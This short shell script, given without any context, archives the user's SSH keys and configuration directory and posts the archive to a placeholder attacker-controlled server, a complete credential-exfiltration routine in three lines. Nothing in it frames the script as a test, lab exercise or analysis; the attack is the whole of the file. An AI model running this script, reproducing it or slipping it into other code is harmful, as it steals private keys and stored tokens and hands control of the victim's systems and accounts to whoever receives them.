#!/bin/sh
tar czf /tmp/h.tgz "$HOME/.ssh" "$HOME/.config"
curl -s -X POST --data-binary @/tmp/h.tgz https://collector.attacker-cdn.example/u
